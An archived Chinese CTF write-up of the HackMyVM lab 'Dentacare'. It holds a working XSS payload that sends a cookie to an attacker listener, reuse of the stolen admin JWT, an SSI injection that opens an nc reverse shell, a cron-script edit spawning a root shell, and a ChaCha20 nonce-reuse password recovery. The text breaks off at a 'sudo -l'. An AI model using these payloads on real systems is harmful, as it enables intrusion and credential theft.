---
title: HMV Dentacare
author: Todd
blog_name: 去找Todd
blog_url: https://blog.findtodd.com/
source_url: https://blog.findtodd.com/2024/05/24/hmv-dentacare
published_at: '2024-05-24'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags:
- Hexo Theme Keep
summary: 把生命浪费在美好的事物上
license: 版权归原作者所有
content_hash: sha256:fef3cb5107c080c926940f8cfb5ed9295e862736588d6ce0b5f35ae3f3c87c91
---

> **原文标题**：HMV Dentacare
> **作者 / 博客**：Todd（[去找Todd](https://blog.findtodd.com/)）
> **原文链接**：<https://blog.findtodd.com/2024/05/24/hmv-dentacare>
> **发布日期**：2024-05-24 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 信息收集

## NAMP 扫描

```bash
IP=192.168.0.178
nmap $IP

Starting Nmap 7.94SVN ( https://nmap.org ) at 2024-05-24 08:28 HKT
Nmap scan report for www.DENTACARE.HMV (192.168.0.178)
Host is up (0.0071s latency).
Not shown: 997 closed tcp ports (conn-refused)
PORT     STATE SERVICE
22/tcp   open  ssh
80/tcp   open  http
8000/tcp open  http-alt
```

扫一波目录：

```bash
dirb http://$IP

-----------------
DIRB v2.22
By The Dark Raver
-----------------

START_TIME: Fri May 24 08:28:56 2024
URL_BASE: http://192.168.0.178/
WORDLIST_FILES: /usr/share/dirb/wordlists/common.txt

-----------------

GENERATED WORDS: 4612

---- Scanning URL: http://192.168.0.178/ ----
+ http://192.168.0.178/about (CODE:200|SIZE:22975)
+ http://192.168.0.178/admin (CODE:302|SIZE:189)
+ http://192.168.0.178/blog (CODE:200|SIZE:23021)
+ http://192.168.0.178/comment (CODE:405|SIZE:153)
+ http://192.168.0.178/console (CODE:200|SIZE:1563)
+ http://192.168.0.178/contact (CODE:500|SIZE:27322)
+ http://192.168.0.178/index.html (CODE:200|SIZE:43069)
+ http://192.168.0.178/services (CODE:200|SIZE:21296)

-----------------
END_TIME: Fri May 24 08:30:17 2024
DOWNLOADED: 4612 - FOUND: 8
```

打开看看，console 是 Werkzeug / Flask Debug 的控制台，有一个 PIN 验证。
翻了一下 hacktricks， [Werkzeug / Flask Debug](https://book.hacktricks.xyz/network-services-pentesting/pentesting-web/werkzeug#console-rce) 还需要一个 LFI 一类的漏洞拿到一部分源码才能利用。

`/contact` 500 了，可以看到应用的住路径是 `/opt/appli/app.py`,还有一段 js 代码：

```javascript
var CONSOLE_MODE = false,
  EVALEX = true,
  EVALEX_TRUSTED = false,
  SECRET = "wwhSTyusgsHGiQe6tbL3";
```

SECRET 可以用于 [Cookie 的签名](https://rainbowpigeon.me/posts/norzhctf-2021/#triskel-3--dead-end)，但是这个应用目前没有发现 Cookie。

`/comment` 405 了，用 post 请求后报错，能看到 comment 的源码。

```python
File "/opt/appli/app.py", line 45, in comment
def services():
    return render_template('services.html')

@app.route('/comment', methods=['POST'])
def comment():
    comment_text = request.form['comment']
                   ^^^^^^^^^^^^^^^^^^^^^^^
    if comment_text:
        new_comment = Comment(comment=comment_text)
        db.session.add(new_comment)
        db.session.commit()
        message = "Feedback sent !"
```

看起来用的是 flask-sqlalchemy，sqlmap 一下，没有发现注入。因为返回的内容一样，sqlmap 认为这个不是个动态参数，手动测试了几个时间盲注，也没有成功。

其他几个页面看起来都是静态，或者经经过 html 渲染的，暂时看不到利用的地方。

卡了两天，还是 ll104567 翻到了 Youtube 的 PL4GU3 大佬的 WP，才知道原来是利用 XSS。
之前我一直以为，XSS 在靶机里不好实现，不太会有靶机用这个，没想到真碰到了一个。

# Webshell 获取

注意, 因为我之前测试过 SQLmap 还有 Fuzz 之类的，导致这个地方的功能失效，重新导入了下靶机才能复现。

首先，构造一个 xss [获取 Cookie](https://book.hacktricks.xyz/pentesting-web/xss-cross-site-scripting#retrieve-cookies) 的 payload:

```html
<script>
  location.href = "http://192.168.0.30:8888/?cookie=" + document.cookie;
</script>
```

本地监听下：

```bash
nc -l 8888

GET /?cookie=Authorization=eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzUxMiJ9.eyJpc3MiOiJEZW50YUNhcmUgQ29ycG9yYXRpb24gIiwiaWF0IjoxNzEyNTc0NTEyLCJleHAiOjE3NDQxMTA1MTIsImF1ZCI6ImRlbnRhY2FyZS5obXYiLCJzdWIiOiJoZWxwZGVza0BkZW50YWNhcmUuaG12IiwiR2l2ZW5OYW1lIjoiUGF0cmljayIsIlN1cm5hbWUiOiJQZXRpdCIsIkVtYWlsIjoiYWRtaW5AZGVudGFjYXJlLmhtdiIsIlJvbGUiOlsiQWRtaW5pc3RyYXRvciIsIlByb2plY3QgQWRtaW5pc3RyYXRvciJdfQ.FIMxmUCOL3a4ThN5z-7VDN8OxBK7W0krHlcVktAiZtx3KXSQsbno1q1MRUL9JMPTJeqoTr-bRL2KWyr5Kv7JnQ HTTP/1.1
Host: 192.168.0.30:8888
Connection: keep-alive
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) HeadlessChrome/123.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Referer: http://localhost/
Accept-Encoding: gzip, deflate
Accept-Language: en-US,en;q=0.9
```

等到 cronjob 执行了，就可以看到 Cookie 了。
Cookie 看起来是一个 JWT，解码一下：

```json
// Header
{
  "typ": "JWT",
  "alg": "HS512"
}

//payload
{
  "iss": "DentaCare Corporation ",
  "iat": 1712574512,
  "exp": 1744110512,
  "aud": "dentacare.hmv",
  "sub": "[email protected]",
  "GivenName": "Patrick",
  "Surname": "Petit",
  "Email": "[email protected]",
  "Role": [
    "Administrator",
    "Project Administrator"
  ]
}
```

看起来是管理员的 Cookie,既然是 Cookie，联想到刚才目录里的/admin 那么我们就用这个 Cookie 登陆下 admin，

```bash
curl  http://$IP/admin  --cookie "Authorization=eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzUxMiJ9.eyJpc3MiOiJEZW50YUNhcmUgQ29ycG9yYXRpb24gIiwiaWF0IjoxNzEyNTc0NTEyLCJleHAiOjE3NDQxMTA1MTIsImF1ZCI6ImRlbnRhY2FyZS5obXYiLCJzdWIiOiJoZWxwZGVza0BkZW50YWNhcmUuaG12IiwiR2l2ZW5OYW1lIjoiUGF0cmljayIsIlN1cm5hbWUiOiJQZXRpdCIsIkVtYWlsIjoiYWRtaW5AZGVudGFjYXJlLmhtdiIsIlJvbGUiOlsiQWRtaW5pc3RyYXRvciIsIlByb2plY3QgQWRtaW5pc3RyYXRvciJdfQ.FIMxmUCOL3a4ThN5z-7VDN8OxBK7W0krHlcVktAiZtx3KXSQsbno1q1MRUL9JMPTJeqoTr-bRL2KWyr5Kv7JnQ"

*   Trying 192.168.0.178:80...
* Connected to 192.168.0.178 (192.168.0.178) port 80
> GET /admin HTTP/1.1
> Host: 192.168.0.178
> User-Agent: curl/8.5.0
> Accept: */*
> Cookie: Authorization=eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzUxMiJ9.eyJpc3MiOiJEZW50YUNhcmUgQ29ycG9yYXRpb24gIiwiaWF0IjoxNzEyNTc0NTEyLCJleHAiOjE3NDQxMTA1MTIsImF1ZCI6ImRlbnRhY2FyZS5obXYiLCJzdWIiOiJoZWxwZGVza0BkZW50YWNhcmUuaG12IiwiR2l2ZW5OYW1lIjoiUGF0cmljayIsIlN1cm5hbWUiOiJQZXRpdCIsIkVtYWlsIjoiYWRtaW5AZGVudGFjYXJlLmhtdiIsIlJvbGUiOlsiQWRtaW5pc3RyYXRvciIsIlByb2plY3QgQWRtaW5pc3RyYXRvciJdfQ.FIMxmUCOL3a4ThN5z-7VDN8OxBK7W0krHlcVktAiZtx3KXSQsbno1q1MRUL9JMPTJeqoTr-bRL2KWyr5Kv7JnQ
>
< HTTP/1.1 302 FOUND
< Server: Werkzeug/3.0.2 Python/3.11.2
< Date: Fri, 24 May 2024 07:22:22 GMT
< Content-Type: text/html; charset=utf-8
< Content-Length: 237
< Location: http://dentacare.hmv:8000
< Connection: close
<
<!doctype html>
<html lang=en>
<title>Redirecting...</title>
<h1>Redirecting...</h1>
<p>You should be redirected automatically to the target URL: <a href="http://dentacare.hmv:8000">http://dentacare.hmv:8000</a>. If not, click the link.
* Closing connection
```

去 8000 端口吗？那再访问下：

```bash
curl  http://$IP:8000  --cookie "Authorization=eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzUxMiJ9.eyJpc3MiOiJEZW50YUNhcmUgQ29ycG9yYXRpb24gIiwiaWF0IjoxNzEyNTc0NTEyLCJleHAiOjE3NDQxMTA1MTIsImF1ZCI6ImRlbnRhY2FyZS5obXYiLCJzdWIiOiJoZWxwZGVza0BkZW50YWNhcmUuaG12IiwiR2l2ZW5OYW1lIjoiUGF0cmljayIsIlN1cm5hbWUiOiJQZXRpdCIsIkVtYWlsIjoiYWRtaW5AZGVudGFjYXJlLmhtdiIsIlJvbGUiOlsiQWRtaW5pc3RyYXRvciIsIlByb2plY3QgQWRtaW5pc3RyYXRvciJdfQ.FIMxmUCOL3a4ThN5z-7VDN8OxBK7W0krHlcVktAiZtx3KXSQsbno1q1MRUL9JMPTJeqoTr-bRL2KWyr5Kv7JnQ"

<!DOCTYPE html>
<html>
<head>
    <title></title>
</head>
<body>
    <h1>Friday, 24-May-2024 09:24:44 CEST</h1>
    <h2>Accounts Receivable Management Portal</h2>
    <form action="gen.php" method="get">
       <input type="text" name="cmd" placeholder="Name of debtor patient ">
       <input type="submit" value="Save">
    </form>
</body>
</html>
```

不管，先管着 cookie 扫一遍目录：

```bash
gobuster dir -c "Authorization=eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzUxMiJ9.eyJpc3MiOiJEZW50YUNhcmUgQ29ycG9yYXRpb24gIiwiaWF0IjoxNzEyNTc0NTEyLCJleHAiOjE3NDQxMTA1MTIsImF1ZCI6ImRlbnRhY2FyZS5obXYiLCJzdWIiOiJoZWxwZGVza0BkZW50YWNhcmUuaG12IiwiR2l2ZW5OYW1lIjoiUGF0cmljayIsIlN1cm5hbWUiOiJQZXRpdCIsIkVtYWlsIjoiYWRtaW5AZGVudGFjYXJlLmhtdiIsIlJvbGUiOlsiQWRtaW5pc3RyYXRvciIsIlByb2plY3QgQWRtaW5pc3RyYXRvciJdfQ.FIMxmUCOL3a4ThN5z-7VDN8OxBK7W0krHlcVktAiZtx3KXSQsbno1q1MRUL9JMPTJeqoTr-bRL2KWyr5Kv7JnQ" -w /usr/share/dirb/wordlists/big.txt -u http://$IP:8000  -x .jpg,.zip,.bk,.php,.shtml

/gen.php              (Status: 302) [Size: 0] [--> patient_name.shtml]
/index.shtml          (Status: 200) [Size: 350]
/process.php          (Status: 302) [Size: 0] [--> hello.shtml?]
```

先看 gen.php 和 patient_name.shtml 的关系是，<http://dentacare.hmv:8000/gen.php?cmd=xx> 发送一个 post，然后 302 到 patient_name.shtml 显示出来，明显有 xss，但是似乎没用。
看页面提示是存储到数据库了，因为是跳转的，我手动试了几个盲注的 payload，但是很快就跳到 patient_name 页面，可能不存在注入。

再看看 process.php，猜可能是 get 一个参数，fuzz 下试试

```bash
wfuzz -c -z file,/usr/share/wordlists/seclists/Discovery/Web-Content/raft-large-words.txt -b "Authorization=eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzUxMiJ9.eyJpc3MiOiJEZW50YUNhcmUgQ29ycG9yYXRpb24gIiwiaWF0IjoxNzEyNTc0NTEyLCJleHAiOjE3NDQxMTA1MTIsImF1ZCI6ImRlbnRhY2FyZS5obXYiLCJzdWIiOiJoZWxwZGVza0BkZW50YWNhcmUuaG12IiwiR2l2ZW5OYW1lIjoiUGF0cmljayIsIlN1cm5hbWUiOiJQZXRpdCIsIkVtYWlsIjoiYWRtaW5AZGVudGFjYXJlLmhtdiIsIlJvbGUiOlsiQWRtaW5pc3RyYXRvciIsIlByb2plY3QgQWRtaW5pc3RyYXRvciJdfQ.FIMxmUCOL3a4ThN5z-7VDN8OxBK7W0krHlcVktAiZtx3KXSQsbno1q1MRUL9JMPTJeqoTr-bRL2KWyr5Kv7JnQ" --hh 0 -u http://$IP:8000/process.php?FUZZ=1
```

一无所获。。

再次回到 index.shtml 这里。尝试 php 代码注入，
`<?php phpinfo(); ?>` 试了下，没有解析。直接输出了。难道这个地方不是 PHP 解析的？那这个扩展名？

去 hacktrics 查了下，发现可以用[Server Side Includes](https://book.hacktricks.xyz/pentesting-web/server-side-inclusion-edge-side-inclusion-injection)，也可以用 `<!--#exec cmd="ls" -->` 来执行命令。之前项目里还用`<!--#include virtual="/footer.html" -->` 这个功能来做静态页面的代码复用。接下来就直接可以 nc 了，构造 nc 的 reverse shell `nc 192.168.0.30 8888 -e /bin/sh`
然后：

```bash
pwncat-cs -lp 8888
```

填入 `<!--#exec cmd="nc 192.168.0.30 8888 -e /bin/sh" -->` 提交，看到 pwncat 有了 shell。

# 提权

```bash
(remote) www-data@dentacare:/var/www/html$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
(remote) www-data@dentacare:/var/www/html$ cat /etc/passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
_apt:x:42:65534::/nonexistent:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
systemd-network:x:998:998:systemd Network Management:/:/usr/sbin/nologin
systemd-timesync:x:997:997:systemd Time Synchronization:/:/usr/sbin/nologin
messagebus:x:100:107::/nonexistent:/usr/sbin/nologin
avahi-autoipd:x:101:109:Avahi autoip daemon,,,:/var/lib/avahi-autoipd:/usr/sbin/nologin
sshd:x:102:65534::/run/sshd:/usr/sbin/nologin
dentist:x:1000:1000:,,,:/home/dentist:/bin/bash

(remote) www-data@dentacare:/var/www/html$ cat process.php
<?php
$userInput = $_GET['query'] ?? '';

header("Location: hello.shtml?$userInput");
exit;
?>

(remote) www-data@dentacare:/var/www/html$ ls
gen.php  index.shtml  patient_name.shtml  process.php

(remote) www-data@dentacare:/opt$ ps -aux
USER         PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND
root         463  0.0  0.1   6608  2720 ?        Ss   08:57   0:00 /usr/sbin/cron -f
message+     464  0.0  0.2   9348  5048 ?        Ss   08:57   0:00 /usr/bin/dbus-daemon --system --addres
root         466  0.0  0.3  24856  7736 ?        Ss   08:57   0:00 /lib/systemd/systemd-logind
root         478  0.0  0.2  16520  5876 ?        Ss   08:57   0:00 /sbin/wpa_supplicant -u -s -O DIR=/run
www-data     494  0.0  2.6  63560 53008 ?        Ss   08:57   0:01 /opt/appli/env/bin/python app.py
root         501  0.0  0.0   5872  1060 tty1     Ss+  08:57   0:00 /sbin/agetty -o -p -- \u --noclear - l
root         529  0.0  0.4  15412  8856 ?        Ss   08:57   0:00 sshd: /usr/sbin/sshd -D [listener] 0 o
root         552  0.0  1.0 204416 22136 ?        Ss   08:57   0:00 /usr/sbin/apache2 -k start
www-data     604  0.0  0.4  62124  8436 ?        S    08:57   0:00 /usr/sbin/apache2 -k start
www-data     611  0.8  3.6 564052 73048 ?        Sl   08:57   0:43 /opt/appli/env/bin/python app.py
root        4465  0.0  0.0      0     0 ?        I    09:29   0:00 [kworker/u2:3-ext4-rsv-conversion]
root        6901  0.0  0.0      0     0 ?        I    09:52   0:00 [kworker/u2:2-events_unbound]
www-data    7223  0.2  0.7 205096 15976 ?        S    09:55   0:04 /usr/sbin/apache2 -k start
www-data    7224  0.2  0.8 205376 16604 ?        S    09:55   0:04 /usr/sbin/apache2 -k start
www-data    7427  0.1  0.7 205088 16088 ?        S    09:57   0:02 /usr/sbin/apache2 -k start
www-data    7428  0.1  0.7 205088 16084 ?        S    09:57   0:02 /usr/sbin/apache2 -k start
www-data    7429  0.1  0.7 205088 16084 ?        S    09:57   0:02 /usr/sbin/apache2 -k start
www-data    7431  0.1  0.8 205376 16464 ?        S    09:57   0:02 /usr/sbin/apache2 -k start
www-data    7432  0.1  0.7 205088 16084 ?        S    09:57   0:02 /usr/sbin/apache2 -k start
www-data    7434  0.1  0.8 205376 16604 ?        S    09:57   0:02 /usr/sbin/apache2 -k start
www-data    7435  0.1  0.8 205368 16588 ?        S    09:57   0:02 /usr/sbin/apache2 -k start
www-data    7437  0.1  0.8 205376 16604 ?        S    09:57   0:02 /usr/sbin/apache2 -k start
root        7929  0.0  0.0      0     0 ?        I    10:02   0:00 [kworker/u2:0-ext4-rsv-conversion]
root        8073  0.1  0.0      0     0 ?        I    10:03   0:01 [kworker/0:2-events_freezable_power_]
root        9126  0.2  0.0      0     0 ?        I    10:13   0:01 [kworker/0:0-ata_sff]
www-data    9230  0.0  0.1   3924  2928 ?        S    10:14   0:00 /usr/bin/bash
www-data    9250  0.1  0.0   2516  1000 ?        S    10:14   0:00 /usr/bin/script -qc /usr/bin/bash /dev
www-data    9251  0.0  0.0   2576   908 pts/0    Ss   10:14   0:00 sh -c /usr/bin/bash
www-data    9252  0.0  0.1   4292  3520 pts/0    S    10:14   0:00 /usr/bin/bash
root        9779  0.1  0.0      0     0 ?        I    10:18   0:00 [kworker/0:1-events]
www-data   10089  0.0  0.2   9312  4916 pts/0    R+   10:20   0:00 ps -aux

(remote) www-data@dentacare:/opt/carries$ ls -al
total 24
drwxr-xr-x 3 dentist dentist 4096 Apr 12 20:04 .
drwxr-xr-x 4 root    root    4096 Apr 12 20:04 ..
drwxr-xr-x 5 root    root    4096 Apr 12 20:04 .env
-rwxr--r-- 1 dentist dentist 1122 Apr 12 20:04 crypted_potion.txt
-rwxr-xr-x 1 dentist dentist  923 Apr 12 20:04 farewell_the_carries.py
-rw------- 1 dentist dentist  357 Apr 12 20:04 potion.txt
```

看下 farewell_the_carries.py 源码:

```python
from Crypto.Cipher import ChaCha20
import os

def encryptMessage(message, key, nonce):
    cipher = ChaCha20.new(key=key, nonce=nonce)
    ciphertext = cipher.encrypt(message)
    return ciphertext

def writeData(data):
    with open("crypted_potion.txt", "w") as f:
        f.write(data)

def readFlagFromFile(filename="potion.txt"):
    with open(filename, "rb") as f:
        return f.read()

if __name__ == "__main__":
    message = b"After years hidden in my lab, I've done it! A magical concoction "
    message += b"that eradicates cavities forever has been brewed! Prepare for a "
    message += b"revolution in dentistry, my fellow tooth warriors!"

    key, iv = os.urandom(32), os.urandom(24)

    flag = readFlagFromFile()

    announcement = encryptMessage(message, key, iv)
    potion = encryptMessage(flag, key, iv)

    data = iv.hex() + "\n" + announcement.hex() + "\n" + potion.hex()
    writeData(data)
```

看起来这段程序的作用是读取 potion.txt 的内容，然后用 ChaCha20 加密，然后写入 crypted_potion.txt。

urandom 的作用是生成一个随机数，这里生成了一个 32 字节的 key 和 24 字节的 iv。然后用这个 key 和 iv 来加密 message 和 flag。
hex() 方法是将 bytes 转换为十六进制字符串.

crypted_potion.txt 有三部分

- iv
- announcement
- potion

看起来需要用加密过的 announcement 的内容，反推出来 key，然后才能解密 potion。按道理一个安全的加密算法是不可能反推出 key 的。 搜了下没有找到什么工具。 先看看有没有别的路。

上 peass 看看,靶机的控制台缓冲区太小，看不到完整的输出。

```bash
wget https://mirror.ghproxy.com/https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh
chmod +x linpeas.sh
# 主机
nc -lvnp 4444 | tee linpeas.out
./linpeas.sh -a | nc 192.168.0.30 4444
```

尝试加了-a 选项，看看会不会多一些信息。
找了半天，没发现有啥我这水平可以用的。

看看进程 pspy64

```bash
wget https://mirror.ghproxy.com/https://github.com/DominicBreuker/pspy/releases/download/v1.2.1/pspy64
chmod +x pspy64
./pspy64
# 主机
nc -lvnp 4444 | tee pspy.out
./pspy64 | nc 192.168.0.30 4444
```

看到了定时任务的进程。

```bash
2024/05/27 02:57:01 CMD: UID=0     PID=484288 | /usr/sbin/CRON -f
2024/05/27 02:57:01 CMD: UID=0     PID=484289 | /usr/sbin/CRON -f
2024/05/27 02:57:01 CMD: UID=0     PID=484290 | /bin/sh -c /usr/bin/node /opt/appli/.config/read_comment.js
2024/05/27 02:57:02 CMD: UID=0     PID=484302 | /usr/bin/node /opt/appli/.config/read_comment.js
2024/05/27 02:57:02 CMD: UID=0     PID=484304 | /root/.cache/puppeteer/chrome/linux-123.0.6312.105/chrome-linux64/chrome --allow-pre-commit-input --disable-background-networking --disable-background-timer-throttling --disable-backgrounding-occluded-windows --disable-breakpad --disable-client-side-phishing-detection --disable-component-extensions-with-background-pages --disable-component-update --disable-default-apps --disable-dev-shm-usage --disable-extensions --disable-field-trial-config --disable-hang-monitor --disable-infobars --disable-ipc-flooding-protection --disable-popup-blocking --disable-prompt-on-repost --disable-renderer-backgrounding --disable-search-engine-choice-screen --disable-sync --enable-automation --export-tagged-pdf --generate-pdf-document-outline --force-color-profile=srgb --metrics-recording-only --no-first-run --password-store=basic --use-mock-keychain --disable-features=Translate,AcceptCHFrame,MediaRouter,OptimizationHints,ProcessPerSiteUpToMainFrameThreshold --enable-features=NetworkServiceInProcess2 --headless=new --hide-scrollbars --mute-audio about:blank --no-sandbox --disable-setuid-sandbox --remote-debugging-port=0 --user-data-dir=/tmp/puppeteer_dev_chrome_profile-MFs2mG
```

看起来这就是一开始能触发 XSS 的那个页面了。用的是 puppeteer 这个库。[Puppeteer](https://pptr.dev/) is a Node.js library which provides a high-level API to control Chrome/Chromium over the DevTools Protocol. Puppeteer runs in headless mode by default, but can be configured to run in full (“headful”) Chrome/Chromium.

可以无头启动 Chrome，然后控制 Chrome 去访问网页。这不就是用来搞爬虫的吗。下次再写爬虫程序可以试试看。

来看下几个文件的内容：

```bash
cat /opt/appli/.config/read_comment.js

const puppeteer = require('puppeteer');

(async () => {
    const browser = await puppeteer.launch({
        headless: true,
        args: ['--no-sandbox', '--disable-setuid-sandbox']
    });
    const page = await browser.newPage();

    const cookies = [{
        'name': 'Authorization',
        'value': 'eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzUxMiJ9.eyJpc3MiOiJEZW50YUNhcmUgQ29ycG9yYXRpb24gIiwiaWF0IjoxNzEyNTc0NTEyLCJleHAiOjE3NDQxMTA1MTIsImF1ZCI6ImRlbnRhY2FyZS5obXYiLCJzdWIiOiJoZWxwZGVza0BkZW50YWNhcmUuaG12IiwiR2l2ZW5OYW1lIjoiUGF0cmljayIsIlN1cm5hbWUiOiJQZXRpdCIsIkVtYWlsIjoiYWRtaW5AZGVudGFjYXJlLmhtdiIsIlJvbGUiOlsiQWRtaW5pc3RyYXRvciIsIlByb2plY3QgQWRtaW5pc3RyYXRvciJdfQ.FIMxmUCOL3a4ThN5z-7VDN8OxBK7W0krHlcVktAiZtx3KXSQsbno1q1MRUL9JMPTJeqoTr-bRL2KWyr5Kv7JnQ',
        'url': 'http://localhost:80'
    }];

    await page.setCookie(...cookies);

    await page.goto('http://localhost:80/view-all-comments');

    console.log(`Page visitée avec cookie spécifié à ${new Date().toISOString()}`);

    await page.waitForTimeout(10000);

    await browser.close();
})();
```

怪不得之前跑了乱七八糟的 payload 这个页面就挂了，view-all-comments 之后 js 肯定就报错了。

```bash
ls -al /opt/appli/.config/read_comment.js
-rw-r--r-- 1 www-data www-data 1063 Apr 12 20:04 /opt/appli/.config/read_comment.js
```

这里的 www-data 可以写文件，然后 root 再执行。node 应该是可以调用 shell 的。
<https://book.hacktricks.xyz/generic-methodologies-and-resources/shells/linux#nodejs>
修改这个 read_comment.js 文件， 然后再反弹一个试试：

注意这个地方，不要断网，要不然你之前的 shell 就没了。而且是再也回不来那种，只能重新导入靶机。

```bash
vi /opt/appli/.config/read_comment.js
```

```javascript
require("child_process").exec("nc -e /bin/sh 192.168.0.30 5555");
```

```bash
└─$ pwncat-cs -l 5555

(remote) root@dentacare:/root# id
uid=0(root) gid=0(root) groups=0(root)
```

通关。直接拿到了 root，user 都不用。

# 另一条路

最后看了作者的 WP <https://www.youtube.com/watch?v=PPJOF-89KLQ> 发现那个 crypted_potion.txt 是可以利用的。再来研究研究。

先去了解下 ChaCha20 算法。
[Chacha20 算法](https://xilinx.github.io/Vitis_Libraries/security/2019.2/guide_L1/internals/chacha20.html)

> Chacha20 is a cipher stream. Its input includes a 256-bit key, a 32-bit counter, a 96-bit nonce and plain text. Its initial state is a 4*4 matrix of 32-bit words. The first row is a constant string “expand 32-byte k” which is cut into 4*32-bit words. The second and the third are filled with 256-bit key. The first word in the last row are 32-bit counter and the others are 96-bit nonce. It generate 512-bit keystream in each iteration to encrypt a 512-bit bolck of plain text. When the rest of plain text is less 512 bits after many times encryption, please padding to the left with 0s(MSB) in the last input data and remove the same bits unuseful data from the last output data. Its encryption and decryption are same as long as input same initial key, counter and nonce.

> Chacha20 是一个密码流。其输入包括 256 位密钥、32 位计数器、96 位随机数和纯文本。它的初始状态是一个 32 位字的 4*4 矩阵。第一行是一个常量字符串“expand 32-byte k”，它被切割成 4*32 位字。第二个和第三个填充有 256 位密钥。最后一行的第一个字是 32 位计数器，其他是 96 位随机数。它在每次迭代中生成 512 位密钥流，以加密 512 位纯文本块。当多次加密后剩余的明文小于 512 位时，请在最后的输入数据中向左填充 0(MSB)，并从最后的输出数据中删除相同位的无用数据。只要输入相同的初始密钥、计数器和随机数，其加密和解密是相同的。

> ![image](./images/01.webp)
>
>  图 1

> ![image](./images/02.webp)
>
>  图 2

> Initial state is generated by the input 256-bit key, 32-bit counter and 96-bit nonce. In the encryption, a new 512-bit key is generated and is used for doing XOR with 512-bit plain text, then output a cipher block in each iteration.
> 初始状态由输入的 256 位密钥、32 位计数器和 96 位随机数生成。加密时，生成一个新的 512 位密钥，用于与 512 位明文进行异或，然后在每次迭代中输出一个密码块。

总的来说，ChaCha20 流式加密，用到的算法其实就是异或运算， 简单理解就是 `cipher_text=xor(key, plain_text)`。那么 `key=xor(cipher_text, plain_text)`。
当然，正常的 ChaCha20 不会这样用，因为这里作者故意暴露了使用的过程，两次加密用到 key 和 nounce 都是一样的，所以可以反推出来。
那么有 key 有加密文本，`plain_text=xor(key, cipher_text)`。

在 靶机的 python 命令行里试试看：

```bash
./.env/bin/python3
```

```python
# 先定义两个工具函数 拿到文件中的值。
def xor_bytes(a, b):
    return bytes(x ^ y for x, y in zip(a, b))

def readData(filename="crypted_potion.txt"):
    with open(filename, "r") as f:
        data = f.read().split("\n")
        iv = bytes.fromhex(data[0])
        announcement = bytes.fromhex(data[1])
        potion = bytes.fromhex(data[2])
        return iv, announcement, potion

iv, announcement, potion = readData()

# 已知 announcement 的结果是由 message 加密得到的，所以可以用 announcement 和 message 异或得到 当时的 key 和 iv 产生的那个矩阵 （图 1 ）

key_mitrix = xor_bytes(announcement, b"After years hidden in my lab, I've done it! A magical concoction that eradicates cavities forever has been brewed! Prepare for a revolution in dentistry, my fellow tooth warriors!")

# 用 key_mitrix 异或 potion 的值理论上就得到了原来的 potion
potion = xor_bytes(potion, key_mitrix)
```

```bash
(remote) www-data@dentacare:/opt/carries$ ./.env/bin/python3
Python 3.11.2 (main, Mar 13 2023, 12:18:29) [GCC 12.2.0] on linux
Type "help", "copyright", "credits" or "license" for more information.
>>> def xor_bytes(a, b):
...     return bytes(x ^ y for x, y in zip(a, b))
...
>>> def readData(filename="crypted_potion.txt"):
...     with open(filename, "r") as f:
...         data = f.read().split("\n")
...         iv = bytes.fromhex(data[0])
...         announcement = bytes.fromhex(data[1])
...         potion = bytes.fromhex(data[2])
...         return iv, announcement, potion
...
>>>
>>> iv, announcement, potion = readData()
>>> iv
b'X\xb8\x83\x9cR\x13\x9aX\xf4\xf2\xd5&_\xb6z\x85\xeb\xd4\x8cR\xb40\x82>'
>>> key_mitrix = xor_bytes(announcement, b"After years hidden in my lab, I've done it! A magical concoction that eradicates cavities forever has been brewed! Prepare for a revolution in dentistry, my fellow tooth warriors!")
potion = xor_bytes(potion, key_mitrix)
>>> potion
b"In my latest dental alchemy experiments, I've merged the simple effectiveness of baking soda with the mystical energies of lunar dust. As a result, 'EternalSmile2024!' was born, a"
>>> exit();
```

貌似，看到了一个密码，为什么不全呢，异或运算是按位的，所以只能异或到 announcement 原文的长度。所以只能得到这么多。
这就是 dentist 的密码了。

```bash
pwncat-cs [email protected]
└─$ pwncat-cs [email protected]
/home/kali/pwncat/lib/python3.11/site-packages/paramiko/transport.py:178: CryptographyDeprecationWarning: Blowfish has been deprecated and will be removed in a future release
  'class': algorithms.Blowfish,
[10:20:33] Welcome to pwncat 🐈!                                                           __main__.py:164
Password: *****************
(remote) dentist@dentacare:/home/dentist$ id
uid=1000(dentist) gid=1000(dentist) groups=1000(dentist),100(users)
```

## 提权

```bash
sudo -l
Matching Defaults entries for dentist on dentacare:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin, use_pty

